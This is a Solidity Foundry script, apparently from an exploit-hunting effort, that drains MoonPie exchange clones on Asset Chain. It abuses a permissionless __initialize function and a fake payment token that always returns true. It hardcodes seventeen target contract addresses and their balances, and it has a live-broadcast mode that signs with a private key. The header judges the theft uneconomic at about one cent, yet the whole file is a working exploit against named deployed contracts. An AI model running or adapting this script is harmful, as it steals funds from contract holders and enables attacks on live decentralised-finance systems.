// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envUint(string calldata name) external view returns (uint256);
    function envString(string calldata name) external view returns (string memory);
    function addr(uint256 privateKey) external view returns (address);
    function createSelectFork(string calldata urlOrAlias) external returns (uint256);
    function deal(address who, uint256 newBalance) external;
    function prank(address sender) external;
    function startPrank(address sender) external;
    function stopPrank() external;
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

contract FakePaymentToken {
    function transferFrom(address, address, uint256) external pure returns (bool) { return true; }
    function transfer(address, uint256) external pure returns (bool) { return true; }
    function approve(address, uint256) external pure returns (bool) { return true; }
    function balanceOf(address) external pure returns (uint256) { return 1; }
    function allowance(address, address) external pure returns (uint256) { return type(uint256).max; }
}

interface IMoonpieV2 {
    struct InitializeParams {
        address token; address paymentToken; address feeReceiver; uint256 tradeFee;
        uint256 maxSupply; uint256 raiseTarget; address initialBuyer; address oracle;
        uint256 initialPurchaseAmount; uint256 teamAllocationCost; uint256 teamAllocationPercentage;
        address uniswapV3Factory; address nonfungiblePositionManager; address owner;
    }
    function __initialize(InitializeParams calldata params) external;
}

/// EX-365 — MoonPie (Asset Chain, chain id 42420) permissionless __initialize takeover.
///
/// VERDICT: NO-GO (category no_go). Live at fresh pin 2263857 (2026-12-30T04:22:53Z):
/// 2 V2 clones hold 0.001788630031055982 xRWA and 15 legacy clones hold 6.8300439 xRWA.
/// V2 clones drain directly via __initialize teamAllocationPercentage=100. Each legacy
/// sub-1-token balance is unlockable by topping up to 1 whole xRWA and buying 1 whole
/// token with a fake payment token (verified fork). Total extractable 6.831832530031 xRWA.
/// Realizable at live Uni V3 xRWA/USDT price ~$0.001478 (8.55x below stale oracle) is
/// ~$0.0101 gross / ~$0.0101 net on Asset Chain; far below $5 and uneconomic to bridge to ETH.
///
/// Env: DRY_RUN (default 1), PRIVATE_KEY (broadcast only; never set for dry-run),
///      RPC_URL, CONFIRM_BROADCAST / ACKNOWLEDGE_NO_GO (run.sh gates).
contract EX365MoonpieSweep {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant XRWA = 0x02afe9989D86a0357fbb238579FE035dc17BcAB0;
    address constant V2_ORACLE = 0x67dFd90607711e98475e70f8B1B30A569d28D5Dc;
    address constant LEGACY_ORACLE = 0xD708c5B2f159Aceb05629243D0FC6baF5aDFE483;
    address constant UNI_V3_FACTORY = 0xa9d53862D01190e78dDAf924a8F497b4F8bb5163;
    address constant NFPM = 0x8804e26B04f52B0183ECE80b797d1c1079956E56;
    address constant XRWA_POOL = 0xD3133BC015E20DDbeF61205e8Cf1A577f966AB15;

    bytes32 constant XRWA_CODEHASH = 0xb1eacea0660f0299f5d475fc716d0fc32f8dc57aa0bc3dc688f82fc505de2f36;
    bytes32 constant V2_CLONE_CODEHASH = 0x7e8a44ecb186972481d8d38569ce352b8390a400847a4568d72060e60adfef3e;
    bytes32 constant LEGACY_CLONE_CODEHASH = 0xb65976754a5b4924f340da16993079f0b490b480e96fd6487b4598e3d678fb41;
    uint256 constant EXPECTED_ORACLE_PRICE = 12639303948786844;
    uint256 constant MAX_THRESHOLD = 1606938044258990275541962092341162602522202993782792835301376;
    uint256 constant EXPECTED_TOTAL_GAIN = 6831832530031055982;
    uint256 constant REQUIRED_PRE_BALANCE = 15785169968944018;
    uint256 constant REQUIRED_AFTER_V2 = 17573800000000000;

    event SweepRun(address indexed actor, bool dryRun, uint256 v2Drained, uint256 legacyDrained, uint256 totalGain, uint256 actorFinalXrwa);

    function _v2Exchanges() internal pure returns (address[] memory a) {
        a = new address[](2);
        a[0] = 0x752B21A8280c121f52089B92a5c026775722d08b;
        a[1] = 0x95171D12D8271c67a2870F8d8ebf6EAD3Ab089fD;
    }
    function _v2Balances() internal pure returns (uint256[] memory a) {
        a = new uint256[](2);
        a[0] = 1682685485759220;
        a[1] = 105944545296762;
    }
    function _legacyExchanges() internal pure returns (address[] memory a) {
        a = new address[](15);
        a[0]  = 0x160fEB9F4cEe730a69D09806b7bB79D8f4C75eB1;
        a[1]  = 0xad7Ab1d879CDaf641B90E9A2c210BA9d0b7EbA92;
        a[2]  = 0xb3C2a6E43ba145Aec45849Fb4998A8642665139a;
        a[3]  = 0xC6AC46006493E1bc91D3f05B27c8cf095D8D90b6;
        a[4]  = 0xe89fED3eCFCCb609cf887A7b8247Dd03ef031376;
        a[5]  = 0xB9baAB46d52a56C5ce13938FE1934Adcc4d669b2;
        a[6]  = 0x1F64E3792288A8a743a40D1236992edDD216F8f0;
        a[7]  = 0x42b6Fce214F3E3E3E0c3eAffAA90D4BD4B12F7bD;
        a[8]  = 0x5347cB96E7879931d8A4546963Df2aEEC1B7F1D7;
        a[9]  = 0x29a37d02F81c4b08ac50ff08264113036ed119b4;
        a[10] = 0x1Cb34d17618D5262cD1250602fbfAb8e92de9c43;
        a[11] = 0x67a12350B1741210A3DDCE7868Bf7732CeBada77;
        a[12] = 0xAa8116604584386C2989D68947e0Db07f84b20eB;
        a[13] = 0xCaA1d1a60b44fc9cec8603dB05a4ce07abE2A19F;
        a[14] = 0x5C4A86C96d3eFA04aB405FF21d540D084Ae597B6;
    }
    function _legacyBalances() internal pure returns (uint256[] memory a) {
        a = new uint256[](15);
        a[0]  = 982426200000000000;
        a[1]  = 940000000000000000;
        a[2]  = 900128000000000000;
        a[3]  = 900000000000000000;
        a[4]  = 774141500000000000;
        a[5]  = 600300000000000000;
        a[6]  = 332502600000000000;
        a[7]  = 320994100000000000;
        a[8]  = 318572200000000000;
        a[9]  = 198784700000000000;
        a[10] = 198394000000000000;
        a[11] = 115614300000000000;
        a[12] = 99186300000000000;
        a[13] = 99000000000000000;
        a[14] = 50000000000000000;
    }

    function _legacyPayments() internal pure returns (uint256[] memory a) {
        a = new uint256[](15);
        a[0]  = 4504000000000000;
        a[1]  = 1090900000000000;
        a[2]  = 1408300000000000;
        a[3]  = 1408300000000000;
        a[4]  = 34812100000000000;
        a[5]  = 2818300000000000;
        a[6]  = 14321500000000000;
        a[7]  = 213900000000000;
        a[8]  = 227300000000000;
        a[9]  = 201200000000000;
        a[10] = 201200000000000;
        a[11] = 3934000000000000;
        a[12] = 143900000000000;
        a[13] = 143900000000000;
        a[14] = 14134200000000000;
    }

    function run() external {
        bool dryRun = vm.envOr("DRY_RUN", uint256(1)) != 0;
        address actor;
        if (dryRun) {
            require(vm.envOr("PRIVATE_KEY", uint256(0)) == 0, "DRY_RUN=1: do not set PRIVATE_KEY");
            vm.createSelectFork(vm.envString("RPC_URL"));
            require(block.chainid == 42420, "chain != 42420");
            actor = address(0x000000000000000000000000000000000000bEEF);
            vm.deal(actor, 1 ether);
            // Local fork funding for simulation only: take 0.02 xRWA from the deep xRWA/USDT pool.
            vm.prank(XRWA_POOL);
            IERC20(XRWA).transfer(actor, 0.02 ether);
            _preflight();
            vm.startPrank(actor);
            _run(actor, dryRun);
            vm.stopPrank();
        } else {
            uint256 pk = vm.envUint("PRIVATE_KEY");
            require(pk != 0, "PRIVATE_KEY required");
            require(block.chainid == 42420, "chain != 42420");
            actor = vm.addr(pk);
            _preflight();
            require(IERC20(XRWA).balanceOf(actor) >= REQUIRED_PRE_BALANCE, "actor xRWA below 0.01578516 xRWA");
            require(actor.balance >= 0.03 ether, "actor native RWA below 0.03 for gas");
            vm.startBroadcast(pk);
            _run(actor, dryRun);
            vm.stopBroadcast();
        }
    }

    function _preflight() internal view {
        require(keccak256(address(XRWA).code) == XRWA_CODEHASH, "xRWA codehash changed");
        (bool ok, bytes memory r) = V2_ORACLE.staticcall(abi.encodeWithSignature("getLatestPrice()"));
        require(ok && r.length >= 64, "oracle read failed");
        uint256 price = abi.decode(r, (uint256));
        require(price == EXPECTED_ORACLE_PRICE, "oracle price changed");
        address[] memory v2 = _v2Exchanges();
        uint256[] memory v2b = _v2Balances();
        for (uint256 i = 0; i < v2.length; i++) {
            require(keccak256(v2[i].code) == V2_CLONE_CODEHASH, "V2 clone codehash changed");
            require(IERC20(XRWA).balanceOf(v2[i]) == v2b[i], "V2 clone balance changed");
        }
        address[] memory leg = _legacyExchanges();
        for (uint256 i = 0; i < leg.length; i++) {
            require(keccak256(leg[i].code) == LEGACY_CLONE_CODEHASH, "legacy clone codehash changed");
        }
    }

    function _run(address actor, bool dryRun) internal {
        uint256 startBal = IERC20(XRWA).balanceOf(actor);
        FakePaymentToken fake = new FakePaymentToken();
        uint256 v2Gain = _drainV2(actor, address(fake));
        require(IERC20(XRWA).balanceOf(actor) >= REQUIRED_AFTER_V2, "insufficient xRWA after V2 drain for legacy topup");
        uint256 legacyGain = _drainLegacy(actor, address(fake));
        uint256 total = v2Gain + legacyGain;
        require(total == EXPECTED_TOTAL_GAIN, "unexpected total gain");
        uint256 finalBal = IERC20(XRWA).balanceOf(actor);
        require(finalBal - startBal == EXPECTED_TOTAL_GAIN, "final delta mismatch");
        emit SweepRun(actor, dryRun, v2Gain, legacyGain, total, finalBal);
    }

    function _drainV2(address actor, address fake) internal returns (uint256 gain) {
        address[] memory exs = _v2Exchanges();
        uint256[] memory bals = _v2Balances();
        for (uint256 i = 0; i < exs.length; i++) {
            uint256 bal = bals[i];
            IMoonpieV2.InitializeParams memory p = IMoonpieV2.InitializeParams({
                token: XRWA, paymentToken: fake, feeReceiver: actor, tradeFee: 0,
                maxSupply: bal, raiseTarget: 1, initialBuyer: actor, oracle: V2_ORACLE,
                initialPurchaseAmount: 0, teamAllocationCost: 1, teamAllocationPercentage: 100,
                uniswapV3Factory: UNI_V3_FACTORY, nonfungiblePositionManager: NFPM, owner: actor
            });
            IMoonpieV2(exs[i]).__initialize(p);
            require(IERC20(XRWA).balanceOf(exs[i]) == 0, "V2 not drained");
            gain += bal;
        }
    }

    function _legacyInitData(address actor, address fake) internal pure returns (bytes memory) {
        return abi.encodeWithSelector(
            bytes4(0x4e1ed5b2),
            XRWA, fake, actor, uint256(0), uint256(1e27), MAX_THRESHOLD,
            actor, LEGACY_ORACLE, uint256(0)
        );
    }

    function _unlockLegacy(address ex, uint256 bal, uint256 payment, address actor, address fake) internal {
        require(IERC20(XRWA).balanceOf(ex) == bal, "legacy balance changed");
        require(bal < 1e18, "legacy balance >= 1 token");
        IERC20(XRWA).transfer(ex, 1e18 - bal);
        (bool ok, bytes memory ret) = ex.call(_legacyInitData(actor, fake));
        require(ok, "legacy init failed");
        (bool okq, bytes memory q) = ex.staticcall(abi.encodeWithSelector(bytes4(0xac762957), payment));
        require(okq && q.length >= 32, "legacy quote failed");
        require(abi.decode(q, (uint256)) == 1e18, "unexpected 1-token quote");
        (ok, ret) = ex.call(abi.encodeWithSelector(bytes4(0x3610724e), payment));
        require(ok, "legacy buy failed");
        require(IERC20(XRWA).balanceOf(ex) == 0, "legacy not drained");
    }

    function _drainLegacy(address actor, address fake) internal returns (uint256 gain) {
        address[] memory exs = _legacyExchanges();
        uint256[] memory bals = _legacyBalances();
        uint256[] memory pays = _legacyPayments();
        for (uint256 i = 0; i < exs.length; i++) {
            _unlockLegacy(exs[i], bals[i], pays[i], actor, fake);
            gain += bals[i];
        }
    }
}
